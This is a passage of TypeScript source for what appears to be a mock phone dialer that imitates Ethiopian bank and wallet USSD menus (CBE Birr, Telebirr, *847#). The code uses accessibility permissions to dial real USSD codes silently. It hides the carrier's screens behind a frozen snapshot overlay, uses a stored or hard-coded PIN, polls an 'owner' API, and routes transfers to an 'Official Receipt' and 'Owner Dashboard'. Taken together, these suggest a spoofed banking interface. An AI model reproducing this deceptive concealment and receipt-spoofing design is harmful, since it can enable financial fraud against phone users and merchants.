      if (results.length >= 4) break;
    }
    return results;
  }, [dialValue, allContacts]);

  const playDtmfTone = (key: string) => {
    if (!keypadSoundOn || typeof window === 'undefined') return;
    try {
      const freqs = DTMF_FREQS[key];
      if (!freqs) return;
      const AudioCtx =
        window.AudioContext ||
        (window as unknown as { webkitAudioContext: typeof AudioContext }).webkitAudioContext;
      if (!AudioCtx) return;
      if (!audioCtxRef.current) {
        audioCtxRef.current = new AudioCtx();
      }
      const ctx = audioCtxRef.current;
      if (ctx.state === 'suspended') void ctx.resume();
      const now = ctx.currentTime;
      const gain = ctx.createGain();
      gain.gain.setValueAtTime(0.04, now);
      gain.gain.exponentialRampToValueAtTime(0.0001, now + 0.085);
      gain.connect(ctx.destination);
      for (const f of freqs) {
        const osc = ctx.createOscillator();
        osc.type = 'sine';
        osc.frequency.setValueAtTime(f, now);
        osc.connect(gain);
        osc.start(now);
        osc.stop(now + 0.09);
      }
    } catch {}
  };

  const handleDigitPress = (digit: string) => {
    try {
      navigator.vibrate?.(10);
    } catch {}
    playDtmfTone(digit);
    const next = `${dialValue}${digit}`;
    setDialValue(next);
  };

  const handleBackspaceTap = () => {
    try {
      navigator.vibrate?.(8);
    } catch {}
    setDialValue((prev) => prev.slice(0, -1));
  };

  const openMessagesForNumber = useCallback((target: string) => {
    const clean = (target || '').trim();
    const bridge = getDialerBridge();
    if (typeof bridge?.openMessages === 'function') {
      try {
        bridge.openMessages(clean);
        return;
      } catch {}
    }
    if (typeof window !== 'undefined') {
      window.location.href = `/messages?phone=${encodeURIComponent(clean)}`;
    }
  }, []);

  const handleBlockNumber = useCallback((target: string) => {
    const clean = target.trim();
    if (!clean) return;
    setBlockedNumbers((prev) => {
      if (prev.includes(clean)) return prev;
      const next = [clean, ...prev];
      try {
        localStorage.setItem(DIALER_BLOCKED_KEY, JSON.stringify(next));
      } catch {}
      return next;
    });
  }, []);

  const handleSaveCustomContact = useCallback(() => {
    if (!addContactPhone || !addContactName.trim()) return;
    const entry: ContactEntry = {
      name: addContactName.trim(),
      phone: addContactPhone.trim(),
    };
    setLocalContacts((prev) => {
      const next = [entry, ...prev];
      try {
        localStorage.setItem(DIALER_LOCAL_CONTACTS_KEY, JSON.stringify(next));
      } catch {}
      return next;
    });
    setAddContactPhone(null);
    setAddContactName('');
  }, [addContactName, addContactPhone]);

  const closeUssdSession = useCallback(() => {
    if (lookupAbortRef.current) {
      lookupAbortRef.current();
      lookupAbortRef.current = null;
    }
    if (lookupDismissTimerRef.current) {
      clearTimeout(lookupDismissTimerRef.current);
      lookupDismissTimerRef.current = null;
    }
    lookupBusyRef.current = false;
    lookupOverlaySettlingRef.current = false;
    try {
      const bridge = getDialerBridge();
      bridge?.cancelSilentUssd?.();
      bridge?.hideLoadingOverlay?.();
    } catch {}
    setUssdStage('idle');
    setUssdInput('');
    setUssdDraft({
      mode: 'menu',
      target: '',
      amount: '',
      receiverName: '',
      pinEntered: '',
      message: '',
      okOnly: false,
      inputType: 'text',
    });
  }, []);

  const showUssdAlert = useCallback((message: string) => {
    setUssdInput('');
    setUssdDraft((prev) => ({
      ...prev,
      message,
      okOnly: true,
      inputType: 'text',
    }));
    setUssdStage('alert');
  }, []);

  const findSavedReceiverName = useCallback(
    (accountOrPhone: string, mode: 'cbe' | 'phone' | 'bank' | 'wallet', entityId?: string): string => {
      const clean = accountOrPhone.replace(/[^0-9a-zA-Z]/g, '');
      const cleanDigits = accountOrPhone.replace(/\D/g, '');
      if (!clean) return '';
      if (mode === 'cbe') {
        const hit = savedAccountReceivers.find((r) => {
          const acc = r.accountNumber.replace(/\D/g, '');
          return acc === cleanDigits || (cleanDigits.length >= 9 && acc.endsWith(cleanDigits.slice(-9)));
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else if (mode === 'bank') {
        const hit = savedBankReceivers.find((r) => {
          if (entityId && r.bankId && r.bankId !== entityId) return false;
          const acc = r.accountNumber.replace(/[^0-9a-zA-Z]/g, '');
          return acc === clean || (cleanDigits.length >= 6 && r.accountNumber.replace(/\D/g, '') === cleanDigits);
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else if (mode === 'wallet') {
        const norm = normalizeEthPhone(cleanDigits);
        const hit = savedWalletReceivers.find((r) => {
          if (entityId && r.walletId && r.walletId !== entityId) return false;
          const acc = normalizeEthPhone(r.accountNumber);
          return (
            r.accountNumber === accountOrPhone ||
            (norm && acc === norm) ||
            (cleanDigits.length >= 9 && r.accountNumber.replace(/\D/g, '').endsWith(cleanDigits.slice(-9)))
          );
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
      } else {
        const norm = normalizeEthPhone(cleanDigits);
        const hit = savedPhoneReceivers.find((r) => {
          const acc = normalizeEthPhone(r.accountNumber);
          return acc === norm || (cleanDigits.length >= 9 && r.accountNumber.replace(/\D/g, '').endsWith(cleanDigits.slice(-9)));
        });
        const cleanHit = hit?.accountName ? sanitizeResolvedReceiverName(hit.accountName) : '';
        if (cleanHit) return cleanHit;
        const cHit = allContacts.find((c) => normalizeEthPhone(c.phone) === norm);
        if (cHit?.name) return cHit.name;
      }
      return '';
    },
    [savedAccountReceivers, savedBankReceivers, savedWalletReceivers, savedPhoneReceivers, allContacts]
  );

  const runSilentUssdLookup = useCallback(
    (opts: {
      lookupKey: string;
      canNativeDial: boolean;
      dialAction: (bridge: Record<string, any>) => void;
      onResolved: (name: string) => void;
      onFallbackOffline: () => void;
      onTimeout: () => void;
      onCancelled: () => void;
    }) => {
      if (lookupAbortRef.current) {
        lookupAbortRef.current();
        lookupAbortRef.current = null;
      }

      lookupBusyRef.current = true;
      lookupOverlaySettlingRef.current = false;
      const bridge = getDialerBridge();
      const canNative = opts.canNativeDial && Boolean(bridge);

      // Collapse soft keyboard and render the clean One UI "USSD code running..." card on Dialer before snapshot
      try {
        ussdInputRef.current?.blur();
        if (typeof document !== 'undefined' && document.activeElement instanceof HTMLElement) {
          document.activeElement.blur();
        }
        bridge?.hideKeyboard?.();
      } catch {}

      setUssdStage('running');
      setUssdInput('');

      let cancelled = false;
      let pollTimer: NodeJS.Timeout | null = null;
      let snapshotDelayTimer: NodeJS.Timeout | null = null;
      let dialDelayTimer: NodeJS.Timeout | null = null;
      let fallbackTimer: NodeJS.Timeout | null = null;
      let maxTimer: NodeJS.Timeout | null = null;

      const winAny = window as unknown as {
        onDialerReceiverNameReceived?: (name: string) => void;
        onDialerUssdOverlayHidden?: () => void;
      };

      const cleanup = () => {
        cancelled = true;
        lookupBusyRef.current = false;
        if (pollTimer) clearInterval(pollTimer);
        if (snapshotDelayTimer) clearTimeout(snapshotDelayTimer);
        if (dialDelayTimer) clearTimeout(dialDelayTimer);
        if (fallbackTimer) clearTimeout(fallbackTimer);
        if (maxTimer) clearTimeout(maxTimer);
        if (winAny.onDialerReceiverNameReceived) {
          delete winAny.onDialerReceiverNameReceived;
        }
      };
      lookupAbortRef.current = () => {
        lookupOverlaySettlingRef.current = false;
        cleanup();
      };

      const resetIdleFromNativeCancel = () => {
        if (cancelled) return;
        cleanup();
        lookupOverlaySettlingRef.current = false;
        lookupAbortRef.current = null;
        // Native cancelLocalUssdSession already dismissed carrier USSD & hides overlay after ~1.1s
        setUssdStage('idle');
        setUssdInput('');
        setUssdDraft({
          mode: 'menu',
          target: '',
          amount: '',
          receiverName: '',
          pinEntered: '',
          message: '',
          okOnly: false,
          inputType: 'text',
        });
      };

      if (lookupDismissTimerRef.current) {
        clearTimeout(lookupDismissTimerRef.current);
        lookupDismissTimerRef.current = null;
      }

      const finishWithResolvedName = (cleanName: string) => {
        if (cancelled) return;
        const isRawTx =
          cleanName.startsWith('__EBIRR_USSD_TX__:') ||
          cleanName.startsWith('__CBE_REAL_TX_OK__:');
        const sanitized = isRawTx ? cleanName : sanitizeResolvedReceiverName(cleanName);
        if (!sanitized) return;
        cleanup();
        lookupOverlaySettlingRef.current = Boolean(canNative && bridge);
        lookupAbortRef.current = null;

        // 1. Place receiver name into the Dialer UI FIRST (still behind the frozen Dialer snapshot)
        opts.onResolved(sanitized);

        // 2. Keep Dialer snapshot up until React paints the name AND Telecom USSD finishes closing
        if (canNative && bridge) {
          if (lookupDismissTimerRef.current) {
            clearTimeout(lookupDismissTimerRef.current);
          }
          lookupDismissTimerRef.current = setTimeout(() => {
            lookupOverlaySettlingRef.current = false;
            lookupDismissTimerRef.current = null;
            try {
              bridge?.hideLoadingOverlay?.();
            } catch {}
            setTimeout(() => {
              const st = ussdStageRef.current;
              if (st !== 'idle' && st !== 'running' && st !== 'alert') {
                ussdInputRef.current?.focus();
              }
            }, 60);
          }, 850);
        }
      };

      winAny.onDialerReceiverNameReceived = (name: string) => {
        if (cancelled) return;
        const raw = String(name || '').trim();
        if (!raw || raw === '__CBE_USSD_CANCELLED__') {
          resetIdleFromNativeCancel();
          return;
        }
        if (raw.startsWith('__CBE_USSD_ERROR__:')) {
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.hideLoadingOverlay?.();
          } catch {}
          showUssdAlert(raw.slice('__CBE_USSD_ERROR__:'.length).trim() || 'Connection problem or invalid MMI code.');
          return;
        }
        if (raw.startsWith('__CBE_REAL_TX_ERR__:')) {
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.hideLoadingOverlay?.();
          } catch {}
          showUssdAlert(raw.slice('__CBE_REAL_TX_ERR__:'.length).trim() || 'Real *847# transfer failed.');
          return;
        }
        if (raw.startsWith('__CBE_REAL_TX_OK__:')) {
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.hideLoadingOverlay?.();
          } catch {}
          opts.onResolved(raw);
          return;
        }
        if (raw.startsWith('__EBIRR_USSD_TX__:')) {
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.hideLoadingOverlay?.();
          } catch {}
          const txText = raw.slice('__EBIRR_USSD_TX__:'.length).trim();
          opts.onResolved(`__EBIRR_USSD_TX__:${txText}`);
          return;
        }
        const clean = sanitizeResolvedReceiverName(raw);
        if (!clean) {
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.hideLoadingOverlay?.();
          } catch {}
          opts.onFallbackOffline();
          return;
        }
        finishWithResolvedName(clean);
      };

      winAny.onDialerUssdOverlayHidden = () => {
        lookupOverlaySettlingRef.current = false;
        setTimeout(() => {
          const st = ussdStageRef.current;
          if (st !== 'idle' && st !== 'running' && st !== 'alert') {
            ussdInputRef.current?.focus();
          }
        }, 60);
      };

      if (canNative && bridge) {
        snapshotDelayTimer = setTimeout(() => {
          snapshotDelayTimer = null;
          if (cancelled) return;
          try {
            bridge.showLoadingOverlay?.();
          } catch {}
          dialDelayTimer = setTimeout(() => {
            dialDelayTimer = null;
            if (cancelled) return;
            try {
              opts.dialAction(bridge);
            } catch {}
          }, 140);
        }, 140);
      }

      const baseUrl = getOwnerApiBaseUrl();
      const pollWebhook = async () => {
        if (cancelled || (typeof navigator !== 'undefined' && navigator.onLine === false)) return;
        try {
          const res = await fetch(
            `${baseUrl}/api/ussd/receiver-webhook?account=${encodeURIComponent(opts.lookupKey)}&clear=true`,
            { cache: 'no-store' }
          );
          if (!res.ok || cancelled) return;
          const data = await res.json();
          const recName = sanitizeResolvedReceiverName(String(data?.event?.name || ''));
          if (recName && recName.length > 1) {
            finishWithResolvedName(recName);
          }
        } catch {}
      };
      pollTimer = setInterval(() => void pollWebhook(), 550);
      void pollWebhook();

      if (!canNative) {
        fallbackTimer = setTimeout(() => {
          if (cancelled) return;
          cleanup();
          lookupAbortRef.current = null;
          opts.onFallbackOffline();
        }, 900);
      } else {
        maxTimer = setTimeout(() => {
          if (cancelled) return;
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.cancelSilentUssd?.();
            bridge?.hideLoadingOverlay?.();
          } catch {}
          opts.onTimeout();
        }, 180_000);
      }
    },
    []
  );

  const getCbeLookupPin = useCallback((): string => {
    try {
      const rawNative = String(getDialerBridge()?.getBankingStateJson?.() || '');
      if (rawNative) {
        const parsed = JSON.parse(rawNative);
        const snap = parsed.syncSnapshotJson ? JSON.parse(String(parsed.syncSnapshotJson)) : {};
        const ext = parsed.bankingExtrasJson ? JSON.parse(String(parsed.bankingExtrasJson)) : {};
        const syncedPin = String(snap?.phoneLookupPin || ext?.phoneLookupPin || '')
          .replace(/\D/g, '')
          .trim();
        if (syncedPin.length >= 4 && syncedPin.length <= 6) {
          try {
            localStorage.setItem('cbebirr_phone_lookup_pin', syncedPin);
          } catch {}
          return syncedPin;
        }
      }
      const localPin = String(localStorage.getItem('cbebirr_phone_lookup_pin') || '')
        .replace(/\D/g, '')
        .trim();
      if (localPin.length >= 4 && localPin.length <= 6) {
        return localPin;
      }
    } catch {}
    return '696969';
  }, []);

  // Silent Account Name Lookup right after "Enter CBE Bank Account" (Identical to Banking app CBE Send Money)
  const performAccountNameLookup = useCallback(
    (accountNum: string, prefillAmtStr = '') => {
      const savedMatch = findSavedReceiverName(accountNum, 'cbe');
      const resolveWithName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        setUssdDraft({
          mode: 'cbe',
          target: accountNum,
          amount: prefillAmtStr,
          receiverName: cleanName,
          pinEntered: '',
          message: `AccountName : ${cleanName}\nBank Account : ${accountNum}\n1 OK\n0 Cancel`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('cbe_confirm');
      };

      if (savedMatch) {
        resolveWithName(savedMatch);
        return;
      }

      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      const canNativeDial =
        Boolean(
          bridge &&
            (typeof bridge.dialCbeLookupUSSD === 'function' ||
              typeof bridge.dialSilentUssdLookup === 'function' ||
              typeof bridge.dialUSSD === 'function')
        ) &&
        liveCallPhone &&
        liveAccessibility;

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        setUssdDraft({
          mode: 'cbe',
          target: accountNum,
          amount: prefillAmtStr,
          receiverName: '',
          pinEntered: '',
          message: `Bank Account : ${accountNum}\nEnter Account Holder Name`,
          okOnly: false,
          inputType: 'text',
        });
        setUssdInput('');
        setUssdStage('cbe_name_fallback');
        return;
      }

      const dialUri = buildSharedUssdDialUri(
        activeCbeUssdProfile.template,
        accountNum,
        prefillAmtStr,
        activeCbeUssdProfile.isDefault,
        'cbe_account'
      );
      const lookupPin = getCbeLookupPin();

      runSilentUssdLookup({
        lookupKey: accountNum,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialCbeLookupUSSD === 'function') {
            b.dialCbeLookupUSSD(dialUri, accountNum, lookupPin);
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(dialUri);
          } else {
            b.dialUSSD?.(dialUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedAccountReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(accountNum, {
              id: map.get(accountNum)?.id || `rec_${Date.now()}`,
              accountNumber: accountNum,
              accountName: cleanName,
            });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          resolveWithName(cleanName);
        },
        onFallbackOffline: () => {
          setUssdDraft({
            mode: 'cbe',
            target: accountNum,
            amount: prefillAmtStr,
            receiverName: '',
            pinEntered: '',
            message: `Bank Account : ${accountNum}\nEnter Account Holder Name`,
            okOnly: false,
            inputType: 'text',
          });
          setUssdInput('');
          setUssdStage('cbe_name_fallback');
        },
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeCbeUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      getCbeLookupPin,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Phone Name Lookup (matches Banking app Send Money Phone USSD profile, e.g. Telebirr *127*2*1*1* or custom)
  const performPhoneNameLookup = useCallback(
    (cleanPhone: string, prefillAmtStr = '') => {
      const savedMatch = findSavedReceiverName(cleanPhone, 'phone');
      const goAmountOrPin = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'phone',
            target: cleanPhone,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: cleanName
              ? `${cleanName} (${cleanPhone})\nየሚስጥር ቁጥር ያስገቡ`
              : 'የሚስጥር ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('phone_pin');
          return;
        }
        setUssdDraft({
          mode: 'phone',
          target: cleanPhone,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: cleanName ? `ለ : ${cleanName}\nስ.ቁ : ${cleanPhone}\nየገንዘብ መጠን` : 'የገንዘብ መጠን',
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('phone_amount');
      };

      if (savedMatch) {
        goAmountOrPin(savedMatch);
        return;
      }

      const tpl = (activePhoneUssdProfile.template || '').trim();
      const shouldRunPhoneLookup =
        !activePhoneUssdProfile.isDefault || /^\*(127|733|847)/.test(tpl);
      if (!shouldRunPhoneLookup) {
        goAmountOrPin('');
        return;
      }

      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      const canNativeDial =
        Boolean(
          bridge &&
            (typeof bridge.dialPhoneLookupUSSD === 'function' ||
              typeof bridge.dialSilentUssdLookup === 'function' ||
              typeof bridge.dialUSSD === 'function')
        ) &&
        liveCallPhone &&
        liveAccessibility;

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goAmountOrPin('');
        return;
      }

      const dialUri = buildSharedUssdDialUri(
        activePhoneUssdProfile.template,
        cleanPhone,
        prefillAmtStr,
        activePhoneUssdProfile.isDefault,
        'phone_number'
      );
      const lookupPin = getCbeLookupPin();

      runSilentUssdLookup({
        lookupKey: cleanPhone,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialPhoneLookupUSSD === 'function') {
            b.dialPhoneLookupUSSD(dialUri, cleanPhone, lookupPin);
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(dialUri);
          } else {
            b.dialUSSD?.(dialUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedPhoneReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(cleanPhone, {
              id: map.get(cleanPhone)?.id || `rec_${Date.now()}`,
              accountNumber: cleanPhone,
              accountName: cleanName,
            });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goAmountOrPin(cleanName);
        },
        onFallbackOffline: () => goAmountOrPin(''),
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activePhoneUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      getCbeLookupPin,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Other Bank Account Name Lookup (*733# / *847# / per-bank custom, identical to CBE Send Money)
  const performBankNameLookup = useCallback(
    (bankId: string, bankLabel: string, cleanAcc: string, prefillAmtStr = '') => {
      const savedName = findSavedReceiverName(cleanAcc, 'bank', bankId);
      const goNextWithBankName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'bank',
            bankId,
            subLabel: bankLabel,
            target: cleanAcc,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: 'Enter PIN',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('bank_pin');
          return;
        }
        setUssdDraft({
          mode: 'bank',
          bankId,
          subLabel: bankLabel,
          target: cleanAcc,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: `Bank : ${bankLabel}\nAccount : ${cleanAcc}\nName : ${cleanName}\nEnter amount`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('bank_amount');
      };

      const goManualBankName = () => {
        setUssdDraft({
          mode: 'bank',
          bankId,
          subLabel: bankLabel,
          target: cleanAcc,
          amount: prefillAmtStr,
          receiverName: '',
          pinEntered: '',
          message: 'Enter Receiver Name',
          okOnly: false,
          inputType: 'text',
        });
        setUssdInput('');
        setUssdStage('bank_name');
      };

      if (savedName) {
        goNextWithBankName(savedName);
        return;
      }

      const bankCfg = BANK_USSD_CONFIG_MAP[bankId];
      const perBankCustomTemplate = (bankCustomUssdMap[bankId] || '').trim();
      const activeTplTrimmed = (activeBankUssdProfile.template || '').trim();
      const isCbe847Active = !perBankCustomTemplate && /^\*847(?:\*|$|#)/i.test(activeTplTrimmed);
      const hasCustomGlobal =
        !activeBankUssdProfile.isDefault &&
        activeBankUssdProfile.id !== CBEBIRR_BANK_USSD_PROFILE_CFG.id &&
        Boolean(activeTplTrimmed);
      const hasLookupSupport = perBankCustomTemplate
        ? true
        : isCbe847Active
          ? Boolean(bankCfg?.cbe847Supported)
          : Boolean(bankCfg?.mpesaSupported || hasCustomGlobal);

      if (!hasLookupSupport) {
        goManualBankName();
        return;
      }

      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      const canNativeDial =
        Boolean(
          bridge &&
            (typeof bridge.dialBankLookupUSSD === 'function' ||
              typeof bridge.dialBankUSSD === 'function' ||
              typeof bridge.dialSilentUssdLookup === 'function' ||
              typeof bridge.dialUSSD === 'function')
        ) &&
        liveCallPhone &&
        liveAccessibility;

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goManualBankName();
        return;
      }

      const effectiveTemplate = perBankCustomTemplate || activeBankUssdProfile.template;
      const isUsingDefault = !perBankCustomTemplate && Boolean(activeBankUssdProfile.isDefault);
      const isCbe847Dial = /^\*847(?:\*|$|#)/i.test(effectiveTemplate.trim());
      const ussdUri = buildSharedUssdDialUri(
        effectiveTemplate,
        cleanAcc,
        prefillAmtStr,
        isUsingDefault,
        'other_banks',
        bankId
      );
      const lookupPin = getCbeLookupPin();

      runSilentUssdLookup({
        lookupKey: cleanAcc,
        canNativeDial,
        dialAction: (b) => {
          const menuStr = String(isCbe847Dial ? (bankCfg?.cbe847MenuNumber || 0) : (bankCfg?.mpesaMenuNumber || 0));
          const hintsStr = (isCbe847Dial ? bankCfg?.cbe847NameHints : bankCfg?.nameHints) || bankLabel;
          if (typeof b.dialBankLookupUSSD === 'function') {
            b.dialBankLookupUSSD(ussdUri, bankId, menuStr, cleanAcc, hintsStr, lookupPin);
          } else if (typeof b.dialBankUSSD === 'function') {
            b.dialBankUSSD(ussdUri, bankId, menuStr, cleanAcc, hintsStr);
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(ussdUri);
          } else {
            b.dialUSSD?.(ussdUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedBankReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === cleanAcc && (r.bankId === bankId || !r.bankId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === cleanAcc && (r.bankId === bankId || !r.bankId)
                    ? { ...r, bankId, accountName: cleanName }
                    : r
                )
              : [{ id: `brec_${Date.now()}`, bankId, accountNumber: cleanAcc, accountName: cleanName }, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goNextWithBankName(cleanName);
        },
        onFallbackOffline: goManualBankName,
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeBankUssdProfile,
      bankCustomUssdMap,
      closeUssdSession,
      findSavedReceiverName,
      getCbeLookupPin,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Wallet Name Lookup (*127# Telebirr / *733# M-PESA / custom wallet USSD, identical to CBE Send Money)
  const performWalletNameLookup = useCallback(
    (walletId: string, walletLabel: string, cleanPhone: string, prefillAmtStr = '') => {
      const savedName = findSavedReceiverName(cleanPhone, 'wallet', walletId);
      const goAmountWithWalletName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'wallet',
            walletId,
            subLabel: walletLabel,
            target: cleanPhone,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: 'የሚስጥር ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('wallet_pin');
          return;
        }
        setUssdDraft({
          mode: 'wallet',
          walletId,
          subLabel: walletLabel,
          target: cleanPhone,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: cleanName
            ? `Wallet : ${walletLabel}\nPhone : ${cleanPhone}\nName : ${cleanName}\nEnter amount`
            : `Wallet : ${walletLabel}\nPhone : ${cleanPhone}\nEnter amount`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('wallet_amount');
      };

      if (savedName) {
        goAmountWithWalletName(savedName);
        return;
      }

      const bridge = getDialerBridge();
      let liveCallPhone = Boolean(permStatus.hasCallPhone);
      let liveAccessibility = Boolean(permStatus.hasAccessibility);
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        try {
          const p = JSON.parse(String(bridge.getPermissionStatusJson() || '{}'));
          if (typeof p?.hasCallPhone === 'boolean') liveCallPhone = p.hasCallPhone;
          if (typeof p?.hasAccessibility === 'boolean') liveAccessibility = p.hasAccessibility;
        } catch {}
      }
      const canNativeDial =
        Boolean(bridge && (typeof bridge.dialWalletUSSD === 'function' || typeof bridge.dialSilentUssdLookup === 'function' || typeof bridge.dialUSSD === 'function')) &&
        liveCallPhone &&
        liveAccessibility;

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goAmountWithWalletName('');
        return;
      }

      const ussdUri = buildSharedUssdDialUri(
        activeWalletUssdProfile.template,
        cleanPhone,
        prefillAmtStr,
        activeWalletUssdProfile.isDefault,
        'other_wallets',
        walletId
      );

      runSilentUssdLookup({
        lookupKey: cleanPhone,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialWalletUSSD === 'function') {
            b.dialWalletUSSD(ussdUri, walletId, cleanPhone);
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(ussdUri);
          } else {
            b.dialUSSD?.(ussdUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedWalletReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === cleanPhone && (r.walletId === walletId || !r.walletId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === cleanPhone && (r.walletId === walletId || !r.walletId)
                    ? { ...r, walletId, accountName: cleanName }
                    : r
                )
              : [{ id: `wrec_${Date.now()}`, walletId, accountNumber: cleanPhone, accountName: cleanName }, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goAmountWithWalletName(cleanName);
        },
        onFallbackOffline: () => goAmountWithWalletName(''),
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeWalletUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Commit transfer / bill / airtime / withdraw across Dialer -> Banking -> Messages -> Official Receipt -> Owner Dashboard
  const executeDialerTransfer = useCallback(
    (
      mode: Exclude<UssdFlowMode, 'menu'>,
      target: string,
      amountStr: string,
      receiverNameInput: string,
      subLabel?: string,
      entityId?: string
    ) => {
      const amt = parseFloat(amountStr);
      if (isNaN(amt) || amt <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amt > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }

      setUssdStage('running');
